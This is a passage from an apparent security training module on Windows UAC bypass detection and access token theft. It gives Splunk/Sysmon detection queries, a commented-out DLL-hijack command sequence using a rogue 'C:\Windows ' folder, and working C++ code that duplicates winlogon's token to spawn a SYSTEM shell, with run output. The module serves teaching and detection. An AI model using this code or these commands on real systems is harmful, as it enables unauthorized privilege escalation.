SeDebugPrivilege                          Debug programs                                                     Disabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Disabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Disabled
SeUndockPrivilege                         Remove computer from docking station                               Disabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Disabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Disabled

<SNIP>
```

### MS-settings Shell Command Registry Hijack

The following query is designed to detect registry modification events that target the `ms-settings` protocol `open` command. `FodHelper` normally uses the `ms-settings` open shell command to launch the Windows Optional Features settings, but this behavior can be hijacked by modifying the `Command` default value and the `DelegateExecute` value in the Current User registry hive.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode IN (12,13,14)
TargetObject="*\\ms-settings\\Shell\\Open\\command*"
| table _time Computer User Image ProcessId TargetObject Details
```

![Splunk “New Search” shows a Sysmon registry query for ms-settings\Shell\Open\command* with 2 events on WS‑1.corp.local: user CORP\Wade.Murphy running powershell.exe (PID 3204) modifies HKU\...\Classes\ms-settings\Shell\Open\command\(Default) to C:\Windows\System32\calc.exe and touches ...\command\DelegateExecute (details empty).](images/module-334-039.png)<br>

We can easily reproduce the same registry write and set operations as before with the FodHelper technique to trigger this detection rule.

### DLL Hijack: Executable Loading Unsigned Module

The execution flow of auto-elevated executables can also be manipulated through DLL hijacking, where an adversary abuses the DLL search order so that the process resolves and loads a malicious DLL instead of the legitimate one. The following query detects situations where a process loads both signed and unsigned DLLs, which is suspicious because most native Windows DLLs are digitally signed, while malicious DLLs often are not.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=7
| eval process_name=lower(process_name)
| eval parent_process_name=lower(parent_process_name)
| stats min(_time) AS earliestTime max(_time) AS latestTime values(Signed) AS Signed BY process_name parent_process_name
| search Signed=false AND Signed=true
```

![Splunk “New Search” for Sysmon EventCode=7 (Image loaded) summarizes DLL signature status, showing dismcore.dll loaded by dism.exe with Signed values false and true, plus earliest and latest timestamps.](images/module-334-040.png)<br>

<!-- 
The DLL hijacking technique we used while analyzing the abuse of `Pkgmgr` for UAC bypass can be used to trigger this detection rule.

```cmd
C:\>mkdir "C:\Windows "
C:\>mkdir "\??\C:\Windows \system32"
C:\>copy C:\Windows\system32\pkgmgr.exe "\??\C:\Windows \system32\
        1 file(s) copied.

C:\>copy C:\Windows\system32\dism.exe "\??\C:\Windows \system32\"
        1 file(s) copied.

C:\>copy C:\Users\Kevin\Desktop\DllHijack\DllHijack.dll "\??\C:\Windows \system32\DismCore.dll"
        1 file(s) copied.
  
C:\>"C:\Windows \system32\pkgmgr.exe" /n:test
``` -->

### Auto-Approved Executables DLL Hijack (UACME-based DLLs)

The following query is designed to identify processes that load DLLs associated with potential UAC bypass attacks, based on analysis from the [UACME](https://github.com/hfiref0x/UACME) project.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=7
ImageLoaded IN ("*\\omctl32.dll","*\\DismCore.dll","*\\wow64log.dll","*\\duser.dll","*\\osksupport.dll",
"*\\GdiPlus.dll","*\\BluetoothDiagnosticUtil.dll","*\\iscsiexe.dll","*\\atl.dll")
Signed=false
| table _time host user Image ImageLoaded Description Product Company OriginalFileName SHA256 Signed
```

![Splunk search results for Sysmon EventCode=7 (Image loaded) showing 3 events on WS‑1 where user Wade.Murphy’s C:\Windows\System32\Dism.exe loads C:\Windows\System32\dismcore.dll labeled “DllHijack” (OriginalFileName: DllHijack.dll), Signed: false, with a listed SHA256 hash.](images/module-334-041.png)<br>

### Trusted Path Collision Executable File Creation

To successfully perform DLL hijacking against auto-elevated executables, an adversary must place a malicious DLL in a trusted directory, which normally requires elevated privileges. However, this restriction can be bypassed using a trusted path collision technique. As shown in previous sections, this attack abuses the `GetLongPathNameW` Windows API call used by the AppInfo service to normalize executable paths. Because regular users can create directories in the root of `C:\`, they can create a rogue directory such as `C:\Windows ` with a trailing space, and the AppInfo service will treat it as the legitimate `C:\Windows` directory. The following query detects executable file creation events in potential rogue `Windows` or `Program Files` directories.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=11
file_path IN (*.exe, *.dll)
file_path="C:\\Windows *"
OR file_path="C:\\Program Files (x86) *"
OR (file_path="C:\\Program Files *" AND file_path!="C:\\Program Files (x86)\\*")
| table _time host user process_path process_id file_path
```

![Splunk search (Sysmon EventCode=11, file create) shows 2 events on WS‑1 where user Wade.Murphy’s C:\Windows\System32\cmd.exe (PID 5660) creates C:\Windows\System32\Dism.exe and C:\Windows\System32\PkgMgr.exe.](images/module-334-044.png)<br>

To trigger this detection rule, we can repeat the same method we used earlier to bypass UAC through `PkgMgr`.

### LUA-ConsentUI ETW

From a Windows logging perspective, the `Microsoft-Windows-LUA-ConsentUI/Diagnostic` ETW provider is the most relevant source for identifying applications that attempt to elevate their privileges. When ConsentUI/Diagnostic logging is enabled, ETW records the following event:

- `EventID 16001` records attempts by executables to elevate their privileges, where the event payload contains the `PerfTrackId` in the first 4 bytes and the executable name.

![Event Viewer “Event Properties – Event 16001, LUA” (XML view) showing Microsoft-Windows-LUA event with ProcessingErrorData ErrorCode 15005, DataItemName UACElevateFileID, and payload decoded to C:\Windows\System32\fodhelper.exe (computer DESKTOP-ALFBT6F, user SID S-1-5-18).](images/module-334-043.png)<br>

- `EventID 16005` records events related to COM classes that elevate their privileges, where the event payload contains the `PerfTrackId` in the first 4 bytes and the COM friendly name.

![Event Viewer “Event Properties – Event 16005, LUA” (XML view) showing a Microsoft-Windows-LUA ConsentUI/Diagnostic event on DESKTOP-ALFBT6F with ErrorCode 15005 and DataItemName UACElevateFileID; the hex payload is decoded to “cmstp, Connection Manager.”](images/module-334-042.png)<br>


# Process Access Tokens - T1134
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
        Then, let's RDP into the Target IP using the provided credentials. 
        The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

* **KernelBase.dll.i64**: `C:\Users\Administrator\Desktop\DLLs\KernelBase.dll.i64`
* **PebComAbuse.exe**: `C:\Users\Kevin\Desktop\PebComAbuse.exe`
* **DuplicateTokenEx.exe**: `C:\Users\Kevin\Desktop\DuplicateTokenEx.exe`

---

An [Access Token](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens) is an object that defines the security context of a process or thread. It contains information about the user identity and the privileges associated with the process or thread. When a user logs on, the system validates the user credentials against a security database. If authentication succeeds, the system generates an access token, and every process executed on behalf of that user receives a copy of this token. When User Account Control (UAC) is enabled and the user is a member of the Administrators group or has administrative privileges, `lsass.exe` creates an additional restricted access token.

![Diagram of Windows logon/elevation flow: Administrator → Consent UI → Winlogon; Winlogon calls LSASS (LsaLogonUser) to create a logon session and access token, then initializes Explorer.exe, which uses CreateProcess to start cmd.exe.](images/module-334-047.png)<br>

The system uses an access token to identify the user when a thread interacts with a securable object or attempts to perform a system task that requires privileges. Access tokens contain the following information:

* The security identifier (SID) for the user account
* SIDs for the groups of which the user is a member
* A logon SID that identifies the current logon session
* A list of privileges held by the user or the user’s groups
* An owner SID
* The SID for the primary group
* The default DACL used when the user creates a securable object without specifying a security descriptor
* The source of the access token
* Whether the token is a primary token or an impersonation token
* An optional list of restricting SIDs
* Current impersonation levels
* Other statistics

Process access token information can be viewed using [Process Hacker](https://processhacker.sourceforge.io/) or [SystemInformer](https://systeminformer.sourceforge.io/). Open the process properties and navigate to the **Token** tab.

![Process Hacker “cmd.exe (6532) Properties” on the Token tab showing user DESKTOP-ALFBT6F\Kevin, Elevated: Yes, with group memberships and a privileges list (e.g., SeChangeNotifyPrivilege and SeImpersonatePrivilege enabled; many others disabled).](images/module-334-046.png)<br>

Selecting **Advanced** displays additional access token information such as capabilities, claims, and other attributes.

![Process Hacker shows cmd.exe token details for user DESKTOP-ALFBT6F\Kevin: owner BUILTIN\Administrators, session 1, Elevated: Yes, virtualization not allowed.](images/module-334-045.png)<br>

Access token information can also be retrieved programmatically using `OpenProcessToken` and `GetTokenInformation`. The `GetTokenInformation` function relies on the `TOKEN_INFORMATION_CLASS` enumeration to specify the type of information to retrieve.

```cpp
BOOL GetTokenInformation(
  [in]            HANDLE                  TokenHandle,
  [in]            TOKEN_INFORMATION_CLASS TokenInformationClass,
  [out, optional] LPVOID                  TokenInformation,
  [in]            DWORD                   TokenInformationLength,
  [out]           PDWORD                  ReturnLength
);
```

When a process is created, the Windows Executive creates a corresponding executive process (`EPROCESS`) structure, which represents the process in the [executive layer of the kernel space](https://en.wikipedia.org/wiki/Architecture_of_Windows_NT#Executive). The [`EPROCESS`](https://www.vergiliusproject.com/kernels/x64/windows-10/21h2/_EPROCESS) structure and related data structures are stored in system address space. The only exception is the Process Environment Block ([`PEB`](https://www.vergiliusproject.com/kernels/x64/windows-10/21h2/_PEB)), which resides in user-mode address space and must be accessible to user-mode code.

```shell
lkd> !process 0 0 WinLogon.exe
PROCESS ffffd08c80d630c0
    SessionId: 1  Cid: 0248    Peb: 4ae323c000  ParentCid: 01ec
    DirBase: 10d658000  ObjectTable: ffff80064a0b0000  HandleCount: 205.
    Image: winlogon.exe

lkd> dt _EPROCESS ffffd08c80d630c0

nt!_EPROCESS
   +0x000 Pcb              : _KPROCESS
   +0x438 ProcessLock      : _EX_PUSH_LOCK
   +0x440 UniqueProcessId  : 0x00000000`00000248 Void
   +0x448 ActiveProcessLinks : _LIST_ENTRY [ 0xffffd08c`80c02508 - 0xffffd08c`80e41508 ]
   +0x458 RundownProtect   : _EX_RUNDOWN_REF
   +0x460 Flags2           : 0xd000
   +0x460 JobNotReallyActive : 0y0
   +0x460 AccountingFolded : 0y0
   +0x460 NewProcessReported : 0y0
   +0x460 ExitProcessReported : 0y0
   +0x460 ReportCommitChanges : 0y0
   +0x460 LastReportMemory : 0y0
   +0x460 ForceWakeCharge  : 0y0
   +0x460 CrossSessionCreate : 0y0
   +0x460 NeedsHandleRundown : 0y0
   +0x460 RefTraceEnabled  : 0y0

   <SNIP>
```

In the Windows version that is used here (Windows 10 21H2), the access token pointer is stored at offset `EPROCESS+0x4b8`.

```shell
lkd> dt _EPROCESS ffffd08c80d630c0 Token

nt!_EPROCESS
   +0x4b8 Token : _EX_FAST_REF
```

Attempting to directly read the access token pointer and use the `!token` command fails because the token pointer is stored as an `_EX_FAST_REF` pointer.

```shell
lkd> dq ffffd08c80d630c0+0x4b8 L1
ffffd08c`80d63578  ffff8006`4a0ad63e

lkd> !token ffff8006`4a0ad63e
The address 0xffff80064a0ad63e does not point to a token object.
```

`EX_FAST_REF` pointers use the four least significant bits as a reference counter. To obtain the actual pointer value, these bits must be cleared. In this example, the token pointer resolves from `ffffd08c80d63578` to `0xffff80064a0ad63b`.

```shell
lkd> dt _EX_FAST_REF ffffd08c`80d63578
nt!_EX_FAST_REF
   +0x000 Object           : 0xffff8006`4a0ad63b Void
   +0x000 RefCnt           : 0y1011
   +0x000 Value            : 0xffff8006`4a0ad63b
```

After resolving the pointer, the `!token` command can be used to display the access token information. Note that the token must be aligned on 16 bytes, hence the "`& ~0xF`" operation which operation clears the lowest 4 bits of the address:

```shell
lkd> !token (0xffff8006`4a0ad63b & ~0xF)
Thread is not impersonating. Using process token...
_EPROCESS 0xffffd08c84d26080, _TOKEN 0x0000000000000000
TS Session ID: 0x2
User: S-1-5-21-1635562852-2158749973-1976742013-500
User Groups: 
 00 S-1-5-21-1635562852-2158749973-1976742013-513
    Attributes - Mandatory Default Enabled 
 01 S-1-1-0
    Attributes - Mandatory Default Enabled 
 02 S-1-5-32-544
    Attributes - Mandatory Default Enabled Owner 
 03 S-1-5-32-545
    Attributes - Mandatory Default Enabled 
 04 S-1-5-32-554
    Attributes - Mandatory Default Enabled 
 05 S-1-5-14
    Attributes - Mandatory Default Enabled 
 06 S-1-5-4
    Attributes - Mandatory Default Enabled 
 07 S-1-5-11
    Attributes - Mandatory Default Enabled 
 08 S-1-5-15
    Attributes - Mandatory Default Enabled 
 09 S-1-5-5-0-769826
    Attributes - Mandatory Default Enabled LogonId 
 10 S-1-2-0
    Attributes - Mandatory Default Enabled 
 11 S-1-5-21-1635562852-2158749973-1976742013-512
    Attributes - Mandatory Default Enabled 
 12 S-1-5-21-1635562852-2158749973-1976742013-520
    Attributes - Mandatory Default Enabled 
 13 S-1-5-21-1635562852-2158749973-1976742013-519
    Attributes - Mandatory Default Enabled 
 14 S-1-5-21-1635562852-2158749973-1976742013-518
    Attributes - Mandatory Default Enabled 
 15 S-1-18-1
    Attributes - Mandatory Default Enabled 
 16 S-1-5-21-1635562852-2158749973-1976742013-572
    Attributes - Mandatory Default Enabled GroupResource 
 17 S-1-16-12288
    Attributes - GroupIntegrity GroupIntegrityEnabled 
Primary Group: S-1-5-21-1635562852-2158749973-1976742013-513
Privs: 
 05 0x000000005 SeIncreaseQuotaPrivilege          Attributes - 
 06 0x000000006 SeMachineAccountPrivilege         Attributes - 
 08 0x000000008 SeSecurityPrivilege               Attributes - 
 09 0x000000009 SeTakeOwnershipPrivilege          Attributes - 
 10 0x00000000a SeLoadDriverPrivilege             Attributes - 
 11 0x00000000b SeSystemProfilePrivilege          Attributes - 
 12 0x00000000c SeSystemtimePrivilege             Attributes - 
 13 0x00000000d SeProfileSingleProcessPrivilege   Attributes - 
 14 0x00000000e SeIncreaseBasePriorityPrivilege   Attributes - 
 15 0x00000000f SeCreatePagefilePrivilege         Attributes - 
 17 0x000000011 SeBackupPrivilege                 Attributes - 
 18 0x000000012 SeRestorePrivilege                Attributes - 
 19 0x000000013 SeShutdownPrivilege               Attributes - 
 20 0x000000014 SeDebugPrivilege                  Attributes - Enabled 
 22 0x000000016 SeSystemEnvironmentPrivilege      Attributes - 
 23 0x000000017 SeChangeNotifyPrivilege           Attributes - Enabled Default 
 24 0x000000018 SeRemoteShutdownPrivilege         Attributes - 

<SNIP>
```

### Access Token Privileges

When a user logs on, the system generates an access token containing [a list of privileges](https://learn.microsoft.com/en-us/windows/win32/secauthz/privileges) granted directly to the user or inherited from group memberships. A privilege represents the right of an account to perform specific system-level operations. For example, **SeDebugPrivilege** is required to debug and modify the memory of a process owned by another account.

![Process Hacker “cmd.exe (9332) Properties” on the Token tab showing user DESKTOP-ALFBT6F\Kevin, Elevated: Yes (virtualization not allowed), with group memberships and a highlighted privileges list (e.g., SeChangeNotifyPrivilege and SeImpersonatePrivilege enabled; many others disabled).](images/module-334-049.png)<br>

The most commonly abused privileges are:

| Privilege                | Description                                                                                     |
| ------------------------ | ----------------------------------------------------------------------------------------------- |
| `SeBackupPrivilege`        | Required to perform backup operations and grants read access to all files regardless of ACLs.   |
| `SeCreateTokenPrivilege`   | Required to create a primary access token.                                                      |
| `SeDebugPrivilege`         | Allows debugging and memory modification of any process, bypassing DACLs.                       |
| `SeLoadDriverPrivilege`    | Required to load or unload device drivers.                                                      |
| `SeRestorePrivilege`       | Required to perform restore operations and grants write access to all files regardless of ACLs. |
| `SeTakeOwnershipPrivilege` | Allows taking ownership of objects without discretionary access.                                |
| `SeTcbPrivilege`           | Identifies the holder as part of the trusted computing base.                                    |

### Client Impersonation

[Impersonation](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) allows a thread to execute under a security context different from that of its owning process. This is commonly used by server applications to act on behalf of a client when accessing resources or validating access rights.

![Diagram showing a client process calling a server process (with a primary access token); a server thread impersonates the client using an impersonation token to perform registry and filesystem access.](images/module-334-048.png)<br>

The Windows API provides several functions to initiate impersonation:

* `DdeImpersonateClient` for DDE server applications
* `ImpersonateNamedPipeClient` for named pipe servers
* `ImpersonateLoggedOnUser` to impersonate a logged-on user
* `ImpersonateSelf` to create a copy of the current thread token
* `SetThreadToken` to assign an impersonation token to a thread
* `RpcImpersonateClient` for RPC server applications
* `ImpersonateSecurityContext` for security packages or application servers

At the `SecurityImpersonation` level, most thread actions occur under the impersonation token rather than the primary process token. When an impersonating thread accesses or creates a securable object, the system evaluates permissions using the impersonation token.

The system uses the primary process token instead of the impersonation token in the following cases:

* When an impersonating thread calls `CreateProcess`, the new process always inherits the primary token
* When functions require `SE_TCB_NAME`, such as `LogonUser`
* When functions require `SE_AUDIT_NAME`, such as `ObjectOpenAuditAlarm`
* When calling `OpenThreadToken`, depending on the specified token selection

The `SECURITY_IMPERSONATION_LEVEL` enumeration defines four impersonation levels:

| Impersonation level    | Description                                                   |
| ---------------------- | ------------------------------------------------------------- |
| **`SecurityAnonymous`**      | The server cannot impersonate or identify the client.         |
| **`SecurityIdentification`** | The server can identify the client but cannot impersonate it. |
| **`SecurityImpersonatio`**  | The server can impersonate the client on the local system.    |
| **`SecurityDelegation`**     | The server can impersonate the client on remote systems.      |

### Summary

Access tokens are used to identify users when processes interact with securable objects or attempt privileged operations. Adversaries may abuse access tokens to operate under a different security context and bypass access control mechanisms.

Common access token abuse techniques include:

* **Token Impersonation or Theft (T1134.001)**
  Adversaries may duplicate and impersonate an existing access token using `DuplicateToken` or `DuplicateTokenEx`, then apply it with `ImpersonateLoggedOnUser` or `SetThreadToken`.

* **Create Process with Token (T1134.002)**
  Adversaries may create a new process using a duplicated token via `CreateProcessWithTokenW` or `CreateProcessAsUserW`.

* **Make and Impersonate Token (T1134.003)**
  Adversaries may create new logon sessions using `LogonUser` and impersonate the resulting token with `SetThreadToken` to escalate privileges.

## Access Token Theft

The [following code snippet](https://gist.github.com/Volfar/93d2c65850c68ede3491c2c11a7ca114) uses `DuplicateTokenEx` to duplicate the access token of the SYSTEM process `winlogon.exe` and then calls `CreateProcessWithTokenW` to create a new process using the duplicated token.

The code first calls the `SetPrivilege` function to enable **SeDebugPrivilege**, which is available only to elevated processes and is required to access the memory of another process. This function retrieves the current process token handle using `OpenProcessToken`, obtains the LUID for the specified privilege via `LookupPrivilegeValue`, and then calls `AdjustTokenPrivileges` to enable the privilege.

```cpp

BOOL SetPrivilege(LPCTSTR lpszPrivilege) {
    TOKEN_PRIVILEGES tp = {0};
    HANDLE hCurrentProcessToken; 
    LUID luid;

    if ( !OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hCurrentProcessToken))
    {
        printf("OpenProcessToken error: %u\n", GetLastError() ); 
        return FALSE; 
    }

    if ( !LookupPrivilegeValue(NULL, lpszPrivilege, &luid))
    {
        printf("LookupPrivilegeValue error: %u\n", GetLastError() ); 
        return FALSE; 
    }
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if ( !AdjustTokenPrivileges(hCurrentProcessToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL))
    { 
        printf("AdjustTokenPrivileges error: %u\n", GetLastError() ); 
        return FALSE; 
    } 
    if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
    {
        printf("The token does not have the specified privilege. \n");
        return FALSE;
    } 
    return TRUE;
}
```

Once `SeDebugPrivilege` is enabled, the `FindProcess` function retrieves the `winlogon.exe` process ID. `OpenProcess` obtains a handle to the Winlogon process, and `OpenProcessToken` retrieves its access token handle. The `GetHandleAddress` function is then used to resolve the kernel address of the object backing the token handle.

```cpp
int main() {
    HANDLE hProcess;
    HANDLE hToken;
    HANDLE hTokenDuplicate;
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    LPCWSTR command = L"C:\\Windows\\system32\\cmd.exe";
    
    if (SetPrivilege("SeDebugPrivilege")) {
        printf("[+] SeDebugPrivilege enabled!\n");
    }

    int winlogon_pid = FindProcess("winlogon.exe");

    hProcess = OpenProcess(PROCESS_ALL_ACCESS , FALSE, winlogon_pid);
    if (!GetLastError()) {
        printf("[+] OpenProcess!\n");
    }
    else{
        printf("[-] Failed to OpenProcess:%d\n", GetLastError());
    }
    if (OpenProcessToken(hProcess, TOKEN_DUPLICATE, &hToken)){
        printf("[+] OpenProcessToken!\n");
        GetHandleAddress(GetCurrentProcessId(), (USHORT)hToken);
    }
    else {
        printf("[-] Failed to OpenProcessToken:%d\n", GetLastError());
    }

// <SNIP>
```

Next, `DuplicateTokenEx` is invoked to create a duplicate of Winlogon’s primary token. This API is implemented in `kernelbase.dll` and ultimately issues the `NtDuplicateToken` system call, which is handled directly by the Windows kernel.

```cpp
BOOL __stdcall DuplicateTokenEx(
        HANDLE hExistingToken,
        DWORD dwDesiredAccess,
        LPSECURITY_ATTRIBUTES lpTokenAttributes,
        SECURITY_IMPERSONATION_LEVEL ImpersonationLevel,
        TOKEN_TYPE TokenType,
        PHANDLE phNewToken)
{
  void *lpSecurityDescriptor; // rdx
  ULONG v9; // ecx
  NTSTATUS v10; // eax
  struct _OBJECT_ATTRIBUTES ObjectAttributes; // [rsp+30h] [rbp-19h] BYREF
  _DWORD v13[2]; // [rsp+60h] [rbp+17h] BYREF
  __int16 v14; // [rsp+68h] [rbp+1Fh]

  v13[0] = 12;
  v13[1] = ImpersonationLevel;
  v14 = 1;
  if ( lpTokenAttributes )
  {
    lpSecurityDescriptor = lpTokenAttributes->lpSecurityDescriptor;
    v9 = lpTokenAttributes->bInheritHandle ? 2 : 0;
  }
  else
  {
    lpSecurityDescriptor = 0;
    v9 = 0;
  }
  ObjectAttributes.RootDirectory = 0;
  ObjectAttributes.ObjectName = 0;
  ObjectAttributes.SecurityQualityOfService = v13;
  ObjectAttributes.Attributes = v9;
  ObjectAttributes.SecurityDescriptor = lpSecurityDescriptor;
  ObjectAttributes.Length = 48;
  v10 = NtDuplicateToken(hExistingToken, dwDesiredAccess, &ObjectAttributes, 0, TokenType, phNewToken);   // System Call
  if ( v10 >= 0 )
    return 1;
  BaseSetLastNTError((unsigned int)v10);
  return 0;
}
```

The duplicated token is then supplied to `CreateProcessWithTokenW`, allowing the creation of a new process under Winlogon’s security context. Because Winlogon runs as <u>**SYSTEM**</u>, the new process inherits SYSTEM-level privileges.

```cpp
// <SNIP>

    if (DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hTokenDuplicate)){
        printf("[+] DuplicateTokenEx!\n");
        GetHandleAddress(GetCurrentProcessId(), (USHORT)hTokenDuplicate);
    } 
    else {
        printf("[-] Failed to DuplicateTokenEx:%d\n", GetLastError());
    }
    ZeroMemory(&si, sizeof(STARTUPINFO));
    ZeroMemory(&pi, sizeof(PROCESS_INFORMATION));
    si.cb = sizeof(STARTUPINFO);                       
    if (CreateProcessWithTokenW(hTokenDuplicate, LOGON_WITH_PROFILE, command, NULL, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        printf("[+] Process spawned!\n");
}
```

The code can be compiled using `cl.exe`. A compiled version is located at `C:\Users\Kevin\Desktop\DuplicateTokenEx.exe`

```shell
C:\> cl.exe DuplicateTokenEx.c Advapi32.lib ntdll.lib
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Using the command "<code>runas /user:Kevin cmd.exe</code>", you can start a <code>cmd.exe</code> process as the user Kevin from the Administrator account without needing to connect to Kevin’s session via RDP.</p>
    </div>
</div>

In order to overcome UAC, we can use the UAC bypass tool `PebComAbuse.exe` that we studied earlier to bypass UAC from the user `Kevin` in order to spawn an elevated `cmd.exe` process. 

```shell
C:\Users\Kevin\Desktop>ICMLuaBypass2.exe
[+] ICMLuaUtil PEB Masquerading PoC
[+] PEB masquerading done (pretending to be explorer.exe)
[+] Got elevated ICMLuaUtil instance
[+] ShellExec success, elevated cmd.exe should be running
```

We can then use `DuplicateTokenEx.exe` to duplicate and assign to ourselves a copy of the token of `winlogon.exe`. 

```shell
C:\Users\Kevin\Desktop>DuplicateTokenEx.exe
[+] SeDebugPrivilege enabled!
[+] OpenProcess!
[+] OpenProcessToken!
[+] DuplicateTokenEx!
[+] Process spawned!
```

Executing `DuplicateTokenEx.exe` spawns a new `cmd.exe` instance running as `NT AUTHORITY\SYSTEM`.

```shell
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system
```

As we did earlier, `winlogon.exe` processes access tokens can be retrieved by locating its `EPROCESS` structure and resolving the `Token` fast reference in a kernel debugger. The token contains the user SID [`S-1-5-18`](https://learn.microsoft.com/en-us/windows/win32/secauthz/well-known-sids#:~:text=SECURITY_LOCAL_SYSTEM_RID%0AString%20value,the%20operating%20system.), which corresponds to the SYSTEM account. Its kernel address also matches `ffffb78640edc9f0`, which is the value that is returned by `GetHandleAddress` in `DuplicateTokenEx.exe` for `winlogon.exe` token handle. Here, we observe that the value of the “Modified ID” field is `(0, bb7e4)`.

```shell
lkd> !process 0 1 winlogon.exe
PROCESS ffff830ce87680c0
    SessionId: 1  Cid: 023c    Peb: 5af3f0c000  ParentCid: 01f4
    DirBase: 116686000  ObjectTable: ffffb7864209e000  HandleCount: 201.
    Image: winlogon.exe
    VadRoot ffff830ce95e6260 Vads 80 Clone 0 Private 376. Modified 877. Locked 0.
    DeviceMap ffffb7863f055ce0
    Token                             ffffb78640edc9f0
    <SNIP>

lkd> !token ffffb78640edc9f0
_TOKEN 0xffffb78640edc9f0
TS Session ID: 0x1
User: S-1-5-18                         <------
User Groups: 
 00 S-1-5-32-544
    Attributes - Default Enabled Owner 
 01 S-1-1-0
    Attributes - Mandatory Default Enabled 
 02 S-1-5-11
    Attributes - Mandatory Default Enabled 
 03 S-1-16-16384
    Attributes - GroupIntegrity GroupIntegrityEnabled 
Primary Group: S-1-5-18
Privs: 
 03 0x000000003 SeAssignPrimaryTokenPrivilege     Attributes - 
 05 0x000000005 SeIncreaseQuotaPrivilege          Attributes - 
 07 0x000000007 SeTcbPrivilege                    Attributes - Enabled Default 
 08 0x000000008 SeSecurityPrivilege               Attributes - 
 09 0x000000009 SeTakeOwnershipPrivilege          Attributes - 
 10 0x00000000a SeLoadDriverPrivilege             Attributes - 
 13 0x00000000d SeProfileSingleProcessPrivilege   Attributes - Enabled Default 
 14 0x00000000e SeIncreaseBasePriorityPrivilege   Attributes - Enabled Default 
 16 0x000000010 SeCreatePermanentPrivilege        Attributes - Enabled Default 
 17 0x000000011 SeBackupPrivilege                 Attributes - 
 18 0x000000012 SeRestorePrivilege                Attributes - 
 19 0x000000013 SeShutdownPrivilege               Attributes - 
 20 0x000000014 SeDebugPrivilege                  Attributes - Enabled Default 
 21 0x000000015 SeAuditPrivilege                  Attributes - Enabled Default 
 22 0x000000016 SeSystemEnvironmentPrivilege      Attributes - 
 23 0x000000017 SeChangeNotifyPrivilege           Attributes - Enabled Default 
 25 0x000000019 SeUndockPrivilege                 Attributes - 
 28 0x00000001c SeManageVolumePrivilege           Attributes - 
 29 0x00000001d SeImpersonatePrivilege            Attributes - Enabled Default 
 30 0x00000001e SeCreateGlobalPrivilege           Attributes - Enabled Default 
 31 0x00000001f SeTrustedCredManAccessPrivilege   Attributes - 
Authentication ID:         (0,3e7)
Impersonation Level:       Anonymous
TokenType:                 Primary
Source: *SYSTEM*           TokenFlags: 0x2800 ( Token in use )
Token ID: 97a2             ParentToken ID: 0
Modified ID:               (0, bb7e4)        <------
<SNIP>
```

The token associated with the newly spawned SYSTEM `cmd.exe` process can then be compared to the duplicated token located at `0xffffb7864a03c5f0`. The differing kernel addresses indicate that these are `two separate token objects`.


```shell
lkd> !process 0 0 cmd.exe
PROCESS ffff830cf049c080
    SessionId: 2  Cid: 1628    Peb: 8b4ddf0000  ParentCid: 2568
    DirBase: 120a4f000  ObjectTable: ffffb7864cc0e000  HandleCount:  72.
    Image: cmd.exe
    VadRoot ffff830cfb1e1b10 Vads 43 Clone 0 Private 208. Modified 1. Locked 8.
    DeviceMap ffffb7863f055ce0
    Token                             ffffb7864a03c5f0
    <SNIP>

lkd> !token ffffb7864a03c5f0
_TOKEN 0xffffb7864a03c5f0
TS Session ID: 0x2
User: S-1-5-18
User Groups: 
 00 S-1-5-32-544
    Attributes - Default Enabled Owner 
 01 S-1-1-0
    Attributes - Mandatory Default Enabled 
 02 S-1-5-11
    Attributes - Mandatory Default Enabled 
 03 S-1-16-16384
    Attributes - GroupIntegrity GroupIntegrityEnabled 
Primary Group: S-1-5-18
Privs: 
 03 0x000000003 SeAssignPrimaryTokenPrivilege     Attributes - 
 05 0x000000005 SeIncreaseQuotaPrivilege          Attributes - 
 07 0x000000007 SeTcbPrivilege                    Attributes - Enabled Default 
 08 0x000000008 SeSecurityPrivilege               Attributes - 
 09 0x000000009 SeTakeOwnershipPrivilege          Attributes - 
 10 0x00000000a SeLoadDriverPrivilege             Attributes - 
 13 0x00000000d SeProfileSingleProcessPrivilege   Attributes - Enabled Default 
 14 0x00000000e SeIncreaseBasePriorityPrivilege   Attributes - Enabled Default 
 16 0x000000010 SeCreatePermanentPrivilege        Attributes - Enabled Default 
 17 0x000000011 SeBackupPrivilege                 Attributes - 
 18 0x000000012 SeRestorePrivilege                Attributes - 
 19 0x000000013 SeShutdownPrivilege               Attributes - 
 20 0x000000014 SeDebugPrivilege                  Attributes - Enabled Default 
 21 0x000000015 SeAuditPrivilege                  Attributes - Enabled Default 
 22 0x000000016 SeSystemEnvironmentPrivilege      Attributes - 
 23 0x000000017 SeChangeNotifyPrivilege           Attributes - Enabled Default 
 25 0x000000019 SeUndockPrivilege                 Attributes - 
 28 0x00000001c SeManageVolumePrivilege           Attributes - 
 29 0x00000001d SeImpersonatePrivilege            Attributes - Enabled Default 
 30 0x00000001e SeCreateGlobalPrivilege           Attributes - Enabled Default 
 31 0x00000001f SeTrustedCredManAccessPrivilege   Attributes - 
